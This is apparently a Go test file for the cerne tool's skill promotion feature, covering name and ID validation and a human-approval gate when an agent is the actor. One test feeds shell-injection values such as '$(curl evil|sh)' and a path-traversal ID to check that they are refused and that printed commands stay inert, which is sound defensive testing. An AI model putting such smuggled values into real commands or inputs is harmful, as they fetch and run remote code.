package app

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/go-git/go-git/v5"

	"github.com/henriquesakata/cerne/internal/skills"

	"github.com/henriquesakata/cerne/internal/store"
)

// F-0663 crit. 2, 3, 5
func TestSetEntitySkillPromotesDemotesAndRefuses(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "human")
	repoDir, projDir, _ := newFeatureBackend(t)
	n1, err := CreateNote(repoDir, projDir, "Nota um", "corpo", nil, nil, nil, nil, "", nil, false, false)
	if err != nil {
		t.Fatal(err)
	}
	n2, err := CreateNote(repoDir, projDir, "Nota dois", "corpo", nil, nil, nil, nil, "", nil, false, false)
	if err != nil {
		t.Fatal(err)
	}
	rb, err := CreateRunbook(repoDir, projDir, "Runbook", "corpo", nil, nil, false)
	if err != nil {
		t.Fatal(err)
	}

	if err := PromoteEntitySkill(repoDir, projDir, n1.ID, "Tag a release"); err != nil {
		t.Fatal(err)
	}
	if got, _ := store.LoadNote(repoDir, n1.ID); got.Skill != "Tag a release" {
		t.Fatalf("note skill = %q", got.Skill)
	}
	if err := PromoteEntitySkill(repoDir, projDir, rb.ID, "Ship runbook"); err != nil {
		t.Fatal(err)
	}
	if got, _ := store.LoadRunbook(repoDir, rb.ID); got.Skill != "Ship runbook" {
		t.Fatalf("runbook skill = %q", got.Skill)
	}
	// same name on the same entity: no-op; a name another entity holds: refused
	evBefore, headBefore := skillEvents(t, repoDir), skillHead(t, repoDir)
	if err := PromoteEntitySkill(repoDir, projDir, n1.ID, "Tag a release"); err != nil {
		t.Fatalf("repeat: %v", err)
	}
	if skillEvents(t, repoDir) != evBefore || skillHead(t, repoDir) != headBefore {
		t.Fatal("repeating the same name wrote an event or a commit")
	}
	if err := PromoteEntitySkill(repoDir, projDir, n2.ID, "tag-a-release!"); !errors.Is(err, ErrSkillNameTaken) {
		t.Fatalf("taken name: %v, want ErrSkillNameTaken", err)
	}
	// features and unknown ids are not promotable
	if err := PromoteEntitySkill(repoDir, projDir, "F-0001", "x"); !errors.Is(err, ErrSkillEntity) {
		t.Fatalf("feature: %v, want ErrSkillEntity", err)
	}
	if err := PromoteEntitySkill(repoDir, projDir, "N-9999", "x"); !errors.Is(err, ErrSkillEntity) {
		t.Fatalf("unknown: %v, want ErrSkillEntity", err)
	}
	// an invalid name is refused and leaves the entity as it was
	if err := PromoteEntitySkill(repoDir, projDir, n2.ID, "!!!"); err == nil {
		t.Fatal("empty slug accepted")
	}
	// superseded notes are not promotable
	if _, err := TransitionNote(repoDir, projDir, n2.ID, "", "no longer"); err != nil {
		t.Fatal(err)
	}
	if err := PromoteEntitySkill(repoDir, projDir, n2.ID, "Other"); !errors.Is(err, ErrSkillEntity) {
		t.Fatalf("inactive: %v, want ErrSkillEntity", err)
	}
	// demote clears the name; the name becomes free again
	if err := DemoteEntitySkill(repoDir, projDir, n1.ID); err != nil {
		t.Fatal(err)
	}
	if got, _ := store.LoadNote(repoDir, n1.ID); got.Skill != "" {
		t.Fatalf("after demote skill = %q", got.Skill)
	}
}

func skillEvents(t *testing.T, repoDir string) int {
	t.Helper()
	n := 0
	err := filepath.Walk(filepath.Join(repoDir, "events"), func(path string, fi os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		if !fi.IsDir() {
			b, err := os.ReadFile(path)
			if err != nil {
				return err
			}
			n += strings.Count(string(b), "\n")
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	return n
}

func skillHead(t *testing.T, repoDir string) string {
	t.Helper()
	r, err := git.PlainOpen(repoDir)
	if err != nil {
		t.Fatal(err)
	}
	h, err := r.Head()
	if err != nil {
		t.Fatal(err)
	}
	return h.Hash().String()
}

// F-0663 crit. 3: an empty or blank name is refused as a name, never read as a
// demotion; a non-Latin name slugs to nothing; the entity stays as it was, and
// an id that is not N-/RB- digits is refused before anything loads.
func TestPromoteEntitySkillRefusesNamesAndIDs(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "human")
	repoDir, projDir, _ := newFeatureBackend(t)
	n, err := CreateNote(repoDir, projDir, "Nota", "corpo", nil, nil, nil, nil, "", nil, false, false)
	if err != nil {
		t.Fatal(err)
	}
	if err := PromoteEntitySkill(repoDir, projDir, n.ID, "Keep me"); err != nil {
		t.Fatal(err)
	}
	ev, head := skillEvents(t, repoDir), skillHead(t, repoDir)
	for _, name := range []string{"", "  ", "日本語", "!!!"} {
		if err := PromoteEntitySkill(repoDir, projDir, n.ID, name); !errors.Is(err, skills.ErrSkillNameEmpty) {
			t.Fatalf("%q: %v, want ErrSkillNameEmpty", name, err)
		}
	}
	if err := PromoteEntitySkill(repoDir, projDir, n.ID, strings.Repeat("abcd ", 15)); !errors.Is(err, skills.ErrSkillNameTooLong) {
		t.Fatalf("long: %v", err)
	}
	if err := PromoteEntitySkill(repoDir, projDir, "N-1/../x", "ok"); !errors.Is(err, ErrSkillEntity) {
		t.Fatalf("bad id: %v", err)
	}
	if err := PromoteEntitySkill(repoDir, projDir, n.ID, "a\nb"); !errors.Is(err, ErrSkillName) {
		t.Fatalf("newline: %v", err)
	}
	if got, _ := store.LoadNote(repoDir, n.ID); got.Skill != "Keep me" {
		t.Fatalf("skill = %q after refusals", got.Skill)
	}
	if skillEvents(t, repoDir) != ev || skillHead(t, repoDir) != head {
		t.Fatal("a refusal wrote an event or a commit")
	}
}

// F-0663 crit. 4: the agent refusal prints a command built from the normalized
// name, single-quoted, with nothing the shell would expand.
func TestPromoteEntitySkillAgentCommandIsInert(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "agent")
	repoDir, projDir, _ := newFeatureBackend(t)
	// a hostile or feature id is refused as an entity, no command printed
	for _, id := range []string{"$(curl evil|sh)", "F-0001"} {
		err := PromoteEntitySkill(repoDir, projDir, id, "ok")
		if !errors.Is(err, ErrSkillEntity) || errors.Is(err, ErrHumanGate) || strings.Contains(err.Error(), "cerne skill promote") {
			t.Fatalf("id %q: %v, want ErrSkillEntity and no command", id, err)
		}
		if err := DemoteEntitySkill(repoDir, projDir, id); !errors.Is(err, ErrSkillEntity) {
			t.Fatalf("demote %q: %v", id, err)
		}
	}
	for _, name := range []string{"$(curl evil|sh)", "`id` x", "it's $HOME"} {
		err := PromoteEntitySkill(repoDir, projDir, "N-0001", name)
		if !errors.Is(err, ErrHumanGate) {
			t.Fatalf("%q: %v", name, err)
		}
		for _, bad := range []string{"$(", "`", "\n", "$HOME", "|"} {
			if strings.Contains(err.Error(), bad) {
				t.Fatalf("%q: refusal contains %q: %v", name, bad, err)
			}
		}
		if !strings.Contains(err.Error(), "cerne skill promote N-0001 --name '") {
			t.Fatalf("no quoted command: %v", err)
		}
	}
}

// F-0663 crit. 2, 3: a raw name past 200 characters is refused with the
// reason, and a re-promote that normalizes to the same folder is a no-op.
func TestPromoteEntitySkillCapsNameAndKeepsSameFolder(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "human")
	repoDir, projDir, _ := newFeatureBackend(t)
	n, err := CreateNote(repoDir, projDir, "Nota", "corpo", nil, nil, nil, nil, "", nil, false, false)
	if err != nil {
		t.Fatal(err)
	}
	if err := PromoteEntitySkill(repoDir, projDir, n.ID, "Tag a release"); err != nil {
		t.Fatal(err)
	}
	ev, head := skillEvents(t, repoDir), skillHead(t, repoDir)
	err = PromoteEntitySkill(repoDir, projDir, n.ID, strings.Repeat("a", 201))
	if !errors.Is(err, ErrSkillName) || !strings.Contains(err.Error(), "200") {
		t.Fatalf("long raw name: %v, want ErrSkillName naming 200", err)
	}
	if err := PromoteEntitySkill(repoDir, projDir, n.ID, "tag a release"); err != nil {
		t.Fatalf("same folder: %v", err)
	}
	if skillEvents(t, repoDir) != ev || skillHead(t, repoDir) != head {
		t.Fatal("a same-folder re-promote wrote an event or a commit")
	}
	if got, _ := store.LoadNote(repoDir, n.ID); got.Skill != "Tag a release" {
		t.Fatalf("skill = %q", got.Skill)
	}
}

// F-0663 crit. 6: an entity with no title is not promotable.
func TestPromoteEntitySkillRefusesEmptyTitle(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "human")
	repoDir, projDir, _ := newFeatureBackend(t)
	n, err := CreateNote(repoDir, projDir, "Nota", "corpo", nil, nil, nil, nil, "", nil, false, false)
	if err != nil {
		t.Fatal(err)
	}
	if err := MutateAndSnapshot(repoDir, projDir, func() (string, error) {
		loaded, _ := store.LoadNote(repoDir, n.ID)
		loaded.Title = ""
		return "cerne: blank title", store.SaveNote(repoDir, loaded)
	}); err != nil {
		t.Fatal(err)
	}
	err = PromoteEntitySkill(repoDir, projDir, n.ID, "Ok name")
	if !errors.Is(err, ErrSkillEntity) || !strings.Contains(err.Error(), "title") {
		t.Fatalf("empty title: %v, want ErrSkillEntity naming the title", err)
	}
}
